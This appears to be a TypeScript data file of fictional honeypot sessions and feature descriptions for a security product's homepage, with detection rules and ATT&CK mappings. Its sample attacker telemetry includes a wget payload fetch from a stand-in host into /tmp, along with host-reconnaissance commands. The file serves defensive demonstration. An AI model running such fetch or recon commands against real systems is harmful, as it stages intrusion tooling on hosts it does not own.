// Synthetic demonstration data for Honeynet V4 public homepage.
// All records are static, fictional, and isolated from any operational backend.

export interface SyntheticEvent {
  id: string;
  eventId: number;
  offsetMs: number;
  timestamp: string;
  type: string;
  category: 'auth' | 'command' | 'file' | 'lifecycle';
  summary: string;
  evidence: string;
  terminalLine?: string;
  ruleMatch?: string;
}

export interface SyntheticSession {
  id: string;
  protocol: string;
  durationSec: number;
  sourceIp: string;
  classification: 'MALICIOUS' | 'SUSPICIOUS' | 'BENIGN';
  modelScore: number;
  sensor: string;
  startedAt: string;
  summary: string;
  events: SyntheticEvent[];
  rules: Array<{ id: string; name: string; severity: 'HIGH' | 'MEDIUM' | 'INFO'; detail: string }>;
  mitre: Array<{ techniqueId: string; name: string; tactic: string; evidenceEventId: number }>;
  aiExplanation: {
    summary: string;
    reasoning: string[];
    uncertainty: string;
  };
  historicalMatches: Array<{
    sessionId: string;
    similarity: number;
    date: string;
    sharedBehaviors: string;
  }>;
}

export const SYNTHETIC_SESSIONS: SyntheticSession[] = [
  {
    id: 'HN-0419',
    protocol: 'SSH',
    durationSec: 18,
    sourceIp: '192.0.2.42',
    classification: 'MALICIOUS',
    modelScore: 0.91,
    sensor: 'cowrie-lab-01',
    startedAt: '2026-12-25T14:32:08Z',
    summary: 'Credential brute-force followed by host reconnaissance and staged payload retrieval attempt.',
    events: [
      {
        id: 'ev-101',
        eventId: 101,
        offsetMs: 0,
        timestamp: '14:32:08.110',
        type: 'cowrie.session.connect',
        category: 'lifecycle',
        summary: 'SSH connection opened on port 2222',
        evidence: 'src=192.0.2.42:51842 proto=ssh client=SSH-2.0-OpenSSH_8.9',
        terminalLine: '[14:32:08] SSH-2.0-OpenSSH_8.9 connected from 192.0.2.42:51842',
      },
      {
        id: 'ev-102',
        eventId: 102,
        offsetMs: 2400,
        timestamp: '14:32:10.510',
        type: 'cowrie.login.failed',
        category: 'auth',
        summary: '3 failed credential attempts (root / admin)',
        evidence: 'username=root attempts=3 outcome=rejected',
        terminalLine: '[14:32:10] auth failed: user=root [redacted] (3 attempts)',
        ruleMatch: 'AUTH_BRUTE_BURST',
      },
      {
        id: 'ev-103',
        eventId: 103,
        offsetMs: 5200,
        timestamp: '14:32:13.310',
        type: 'cowrie.login.success',
        category: 'auth',
        summary: 'Disposable lab account accepted into emulated shell',
        evidence: 'username=lab_operator outcome=accepted',
        terminalLine: '[14:32:13] session authenticated: lab_operator@decoy-01',
      },
      {
        id: 'ev-104',
        eventId: 104,
        offsetMs: 9100,
        timestamp: '14:32:17.210',
        type: 'cowrie.command.input',
        category: 'command',
        summary: 'System & privilege enumeration: uname -a; id; cat /etc/issue',
        evidence: 'input="uname -a; id; cat /etc/issue"',
        terminalLine: 'lab_operator@decoy-01:~$ uname -a; id; cat /etc/issue\nLinux decoy-01 5.15.0-91-generic x86_64 GNU/Linux\nuid=1001(lab_operator) gid=1001(lab_operator)',
        ruleMatch: 'HOST_DISCOVERY_SEQ',
      },
      {
        id: 'ev-105',
        eventId: 105,
        offsetMs: 13800,
        timestamp: '14:32:21.910',
        type: 'cowrie.command.input',
        category: 'command',
        summary: 'Tool transfer attempt blocked by isolated egress policy',
        evidence: 'input="wget http://198.51.100.77/probe.sh -O /tmp/p.sh"',
        terminalLine: 'lab_operator@decoy-01:~$ wget http://198.51.100.77/probe.sh -O /tmp/p.sh\nwget: unable to resolve or reach external host (egress isolated)',
        ruleMatch: 'STAGED_FETCH_ATTEMPT',
      },
      {
        id: 'ev-106',
        eventId: 106,
        offsetMs: 18000,
        timestamp: '14:32:26.110',
        type: 'cowrie.session.closed',
        category: 'lifecycle',
        summary: 'Session closed after 18.0s',
        evidence: 'duration_sec=18.00 exit=eof',
        terminalLine: '[14:32:26] connection closed (duration 18.00s)',
      },
    ],
    rules: [
      { id: 'R-01', name: 'Repeated Authentication Failure', severity: 'MEDIUM', detail: '3 failed login attempts preceded accepted shell access (#102).' },
      { id: 'R-04', name: 'Host Discovery Sequence', severity: 'MEDIUM', detail: 'Chained uname, id, and OS release inspection (#104).' },
      { id: 'R-09', name: 'External Payload Fetch Attempt', severity: 'HIGH', detail: 'wget invocation targeting /tmp/p.sh in emulated shell (#105).' },
    ],
    mitre: [
      { techniqueId: 'T1110.001', name: 'Password Guessing', tactic: 'Credential Access', evidenceEventId: 102 },
      { techniqueId: 'T1082', name: 'System Information Discovery', tactic: 'Discovery', evidenceEventId: 104 },
      { techniqueId: 'T1105', name: 'Ingress Tool Transfer', tactic: 'Command and Control', evidenceEventId: 105 },
    ],
    aiExplanation: {
      summary: 'Recorded telemetry shows automated credential probing followed immediately by host enumeration and an isolated wget payload fetch.',
      reasoning: [
        'Events #102-#103 match sequential brute-force behavior before shell entry.',
        'Command #104 combines OS fingerprinting with privilege checks in a single line.',
        'Command #105 attempted an external fetch, which remained contained inside Cowrie with no host impact.',
      ],
      uncertainty: 'Random Forest score 0.91 reflects uncalibrated tree-vote support on synthetic training features, not confirmed attacker attribution or probability of compromise.',
    },
    historicalMatches: [
      { sessionId: 'HN-0388', similarity: 86, date: '2026-12-23 09:14 UTC', sharedBehaviors: 'T1110.001, T1082, T1105 · wget /tmp pattern' },
      { sessionId: 'HN-0312', similarity: 71, date: '2026-12-19 21:40 UTC', sharedBehaviors: 'T1082, SSH-2.0-OpenSSH_8.9 client fingerprint' },
    ],
  },
  {
    id: 'HN-0420',
    protocol: 'SSH',
    durationSec: 11,
    sourceIp: '192.0.2.88',
    classification: 'SUSPICIOUS',
    modelScore: 0.64,
    sensor: 'cowrie-lab-01',
    startedAt: '2026-12-25T15:04:19Z',
    summary: 'Single-pass environment enumeration without download or persistence commands.',
    events: [
      {
        id: 'ev-201',
        eventId: 201,
        offsetMs: 0,
        timestamp: '15:04:19.000',
        type: 'cowrie.session.connect',
        category: 'lifecycle',
        summary: 'SSH connection opened on port 2222',
        evidence: 'src=192.0.2.88:44210 proto=ssh client=SSH-2.0-Paramiko_3.4',
        terminalLine: '[15:04:19] SSH-2.0-Paramiko_3.4 connected from 192.0.2.88:44210',
      },
      {
        id: 'ev-202',
        eventId: 202,
        offsetMs: 3200,
        timestamp: '15:04:22.200',
        type: 'cowrie.login.success',
        category: 'auth',
        summary: 'Accepted disposable lab login on first attempt',
        evidence: 'username=lab_operator outcome=accepted',
        terminalLine: '[15:04:22] session authenticated: lab_operator@decoy-01',
      },
      {
        id: 'ev-203',
        eventId: 203,
        offsetMs: 7100,
        timestamp: '15:04:26.100',
        type: 'cowrie.command.input',
        category: 'command',
        summary: 'Account and architecture check: whoami && lscpu',
        evidence: 'input="whoami && lscpu"',
        terminalLine: 'lab_operator@decoy-01:~$ whoami && lscpu\nlab_operator\nArchitecture: x86_64',
        ruleMatch: 'HOST_DISCOVERY_SEQ',
      },
      {
        id: 'ev-204',
        eventId: 204,
        offsetMs: 11000,
        timestamp: '15:04:30.000',
        type: 'cowrie.session.closed',
        category: 'lifecycle',
        summary: 'Session closed after 11.0s',
        evidence: 'duration_sec=11.00 exit=eof',
        terminalLine: '[15:04:30] connection closed (duration 11.00s)',
      },
    ],
    rules: [
      { id: 'R-04', name: 'Host Discovery Sequence', severity: 'MEDIUM', detail: 'Automated Paramiko client inspected user identity and CPU architecture (#203).' },
    ],
    mitre: [
      { techniqueId: 'T1082', name: 'System Information Discovery', tactic: 'Discovery', evidenceEventId: 203 },
    ],
    aiExplanation: {
      summary: 'Paramiko automation verified user identity and CPU architecture before disconnecting without staging payloads.',
      reasoning: [
        'No credential brute-force occurred prior to login (#202).',
        'Discovery commands (#203) overlap with routine inventory scripts and require analyst context.',
      ],
      uncertainty: 'Score 0.64 indicates moderate feature overlap with reconnaissance; insufficient evidence of malicious intent.',
    },
    historicalMatches: [
      { sessionId: 'HN-0312', similarity: 68, date: '2026-12-19 21:40 UTC', sharedBehaviors: 'T1082 · short-lived discovery' },
    ],
  },
  {
    id: 'HN-0421',
    protocol: 'SSH',
    durationSec: 6,
    sourceIp: '198.51.100.14',
    classification: 'BENIGN',
    modelScore: 0.14,
    sensor: 'cowrie-lab-01',
    startedAt: '2026-12-25T15:18:40Z',
    summary: 'Routine banner probe and clean disconnect without authentication or shell commands.',
    events: [
      {
        id: 'ev-301',
        eventId: 301,
        offsetMs: 0,
        timestamp: '15:18:40.000',
        type: 'cowrie.session.connect',
        category: 'lifecycle',
        summary: 'SSH handshake initiated on port 2222',
        evidence: 'src=198.51.100.14:59012 proto=ssh client=SSH-2.0-OpenSSH_9.3',
        terminalLine: '[15:18:40] SSH-2.0-OpenSSH_9.3 connected from 198.51.100.14:59012',
      },
      {
        id: 'ev-302',
        eventId: 302,
        offsetMs: 6000,
        timestamp: '15:18:46.000',
        type: 'cowrie.session.closed',
        category: 'lifecycle',
        summary: 'Client disconnected cleanly after banner exchange',
        evidence: 'duration_sec=6.00 exit=eof',
        terminalLine: '[15:18:46] connection closed (duration 6.00s)',
      },
    ],
    rules: [],
    mitre: [],
    aiExplanation: {
      summary: 'Connection-only handshake with no authentication attempts, commands, or file transfers.',
      reasoning: ['Insufficient behavioral evidence for threat escalation.'],
      uncertainty: 'No post-authentication telemetry was generated.',
    },
    historicalMatches: [],
  },
];

export const EXPLODED_STAGES = [
  {
    id: 'stage-01',
    code: 'STAGE 01 — DECEPTION',
    layerLabel: 'Layers 01–02 / Smoked Glass & Outer Housing',
    heading: 'A controlled environment.',
    description: 'An isolated Linux honeypot provides a monitored environment for authorized security research.',
    telemetryNote: 'Cowrie emulated SSH shell · Zero host execution',
  },
  {
    id: 'stage-02',
    code: 'STAGE 02 — OBSERVATION',
    layerLabel: 'Layer 03 / Honeycomb Sensor Array',
    heading: 'Every session leaves evidence.',
    description: 'Authentication events, commands and file interactions are captured and organized into sessions.',
    telemetryNote: 'Microsecond UTC indexing · Credential redaction',
  },
  {
    id: 'stage-03',
    code: 'STAGE 03 — INTELLIGENCE',
    layerLabel: 'Layers 04–05 / Processing Core & Circuit Board',
    heading: 'Patterns become intelligence.',
    description: 'Detection rules, machine learning and optional local AI help analysts interpret recorded behavior.',
    telemetryNote: 'Random Forest + ATT&CK rules + local Ollama',
  },
  {
    id: 'stage-04',
    code: 'STAGE 04 — INVESTIGATION',
    layerLabel: 'Layer 06 / Base & Reassembled System',
    heading: 'Follow the evidence.',
    description: 'Replay sessions, compare historical activity and create evidence-based incident reports.',
    telemetryNote: 'Deterministic PDF/CSV/JSON exports + SHA-256',
  },
] as const;

export const PLATFORM_CAPABILITIES = [
  {
    index: '01',
    title: 'Interactive Honeypot',
    subtitle: 'Isolated Cowrie SSH emulation',
    summary: 'Presents a convincing, disposable Linux filesystem and shell inside Docker without exposing host resources or executing real payloads.',
    specLabel: 'ENVIRONMENT',
    specValue: 'Cowrie 2.x · Emulated POSIX filesystem · Egress isolated',
    previewLines: [
      'ssh -p 2222 lab_operator@127.0.0.1',
      'Banner: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3',
      'Filesystem: /home/lab_operator (synthetic)',
      'Host execution: DISABLED (emulated shell)',
    ],
  },
  {
    index: '02',
    title: 'Real-Time Monitoring',
    subtitle: 'Authenticated SSE stream with polling fallback',
    summary: 'Streams new telemetry batches over Server-Sent Events with Last-Event-ID cursor recovery, deduplication, and bounded client buffers.',
    specLabel: 'STREAMING',
    specValue: 'GET /api/events/stream · 15s heartbeats · 500-event buffer',
    previewLines: [
      '14:32:08.110Z  cowrie.session.connect   192.0.2.42:51842',
      '14:32:10.510Z  cowrie.login.failed      root [redacted]',
      '14:32:17.210Z  cowrie.command.input     uname -a; id',
      '14:32:21.910Z  cowrie.command.input     wget 198.51.100.77',
    ],
  },
  {
    index: '03',
    title: 'Machine Learning',
    subtitle: 'Explainable Random Forest classification',
    summary: 'Evaluates reconstructed session features into BENIGN, SUSPICIOUS, or MALICIOUS classes with explicit uncalibrated score disclaimers and manual-review flags.',
    specLabel: 'CLASSIFIER',
    specValue: 'RandomForestClassifier · Uncalibrated tree-vote ratio',
    previewLines: [
      'Predicted Class: MALICIOUS (tree-vote ratio: 0.9100)',
      'Top signals: external_fetch=1, recon_cmd=1, login_attempts=3',
      'Review Gate: Flagged for analyst verification',
      'Note: Score is not a calibrated probability',
    ],
  },
  {
    index: '04',
    title: 'MITRE ATT&CK',
    subtitle: 'Evidence-grounded technique mapping',
    summary: 'Maps deterministic rules directly to ATT&CK techniques and cites exact database event IDs so analysts can verify every candidate.',
    specLabel: 'TECHNIQUE MAP',
    specValue: 'STIX-backed local catalog · Candidate status only',
    previewLines: [
      'T1110.001  Password Guessing          -> Event #102',
      'T1082      System Info Discovery      -> Event #104',
      'T1105      Ingress Tool Transfer      -> Event #105',
      'Mapping status: Candidate (requires analyst review)',
    ],
  },
  {
    index: '05',
    title: 'Historical Correlation',
    subtitle: 'Behavioral similarity across past sessions',
    summary: 'Compares normalized command categories, event sequences, ATT&CK candidates, and timing without equating IP addresses to individuals.',
    specLabel: 'MEMORY ENGINE',
    specValue: '8 weighted behavioral dimensions · 0-100 resemblance',
    previewLines: [
      'HN-0388  86/100 resemblance  (T1110.001 + T1082 + T1105)',
      'HN-0312  71/100 resemblance  (T1082 + OpenSSH_8.9 client)',
      'IP Equality: EXCLUDED from identity scoring',
      'Comparison: Side-by-side timeline & feature diff',
    ],
  },
  {
    index: '06',
    title: 'Session Replay',
    subtitle: 'Timestamp-accurate forensic playback',
    summary: 'Reconstructs recorded events using real inter-event intervals with 0.5x–8x playback speeds, optional idle skipping, and bounded 1,000-event window navigation.',
    specLabel: 'FORENSICS',
    specValue: '0.5x–8x speed · Idle skip toggle · 10k+ event paging',
    previewLines: [
      '[00:00.0]  connect 192.0.2.42:51842',
      '[00:02.4]  login.failed (3 attempts)',
      '[00:05.2]  login.success lab_operator',
      '[00:09.1]  uname -a; id; cat /etc/issue',
    ],
  },
  {
    index: '07',
    title: 'AI Copilot',
    subtitle: 'Local Ollama RAG with deterministic fallback',
    summary: 'Streams grounded explanations from local Qwen3.5:9b with clickable session/event citations, falling back cleanly to deterministic summaries when offline.',
    specLabel: 'LOCAL AI',
    specValue: '127.0.0.1:11434 · Qwen3.5:9b · SHA-256 digest verified',
    previewLines: [
      'Evidence retrieved: Session HN-0419 (6 events, 3 rules)',
      'Citations validated: HN-0419, #102, #104, #105',
      'Telemetry boundary: Untrusted input treated as data only',
      'Offline fallback: Deterministic summary preserved',
    ],
  },
  {
    index: '08',
    title: 'Incident Reports',
    subtitle: 'Scoped PDF, CSV, and JSON exports',
    summary: 'Generates deterministic reports scoped to exact half-open UTC windows or individual targets, complete with analyst annotations and SHA-256 integrity digests.',
    specLabel: 'REPORTING',
    specValue: 'A4 PDF 1.4 · Formula-safe CSV · Canonical JSON',
    previewLines: [
      'Scope: Session HN-0419 (UTC)',
      'Sections: Summary, Metrics, ATT&CK, ML, Notes, Limitations',
      'CSV Injection Guard: Active (=, +, -, @ neutralized)',
      'Integrity: SHA-256 checksum stored per artifact',
    ],
  },
] as const;

export const ARCHITECTURE_COMPONENTS = [
  { name: 'Tailscale', role: 'Private Mesh', detail: 'Restricts remote tester ingress to TCP 2222 without exposing dashboard or API.' },
  { name: 'Docker', role: 'Container Isolation', detail: 'Sandboxes Cowrie with read-only mounts and no host command bridge.' },
  { name: 'Cowrie', role: 'SSH/Telnet Decoy', detail: 'Emulates Linux shell and captures structured JSON telemetry.' },
  { name: 'Python', role: 'Ingestion & Pipeline', detail: 'Deduplicates events, redacts secrets, and reconstructs sessions.' },
  { name: 'SQLite', role: 'Indexed Store', detail: 'WAL-mode storage with microsecond UTC bounds and audit logs.' },
  { name: 'FastAPI', role: 'Authenticated API', detail: 'RBAC, MFA/TOTP, CSRF protection, and SSE event streaming.' },
  { name: 'Random Forest', role: 'ML Classifier', detail: 'Feature-based session scoring with manual-review gating.' },
  { name: 'Ollama', role: 'Local Qwen3.5:9b', detail: 'Optional localhost-only AI explanations with digest checks.' },
  { name: 'React', role: 'SOC Console', detail: 'TypeScript investigation workspace, replay, and reporting UI.' },
] as const;
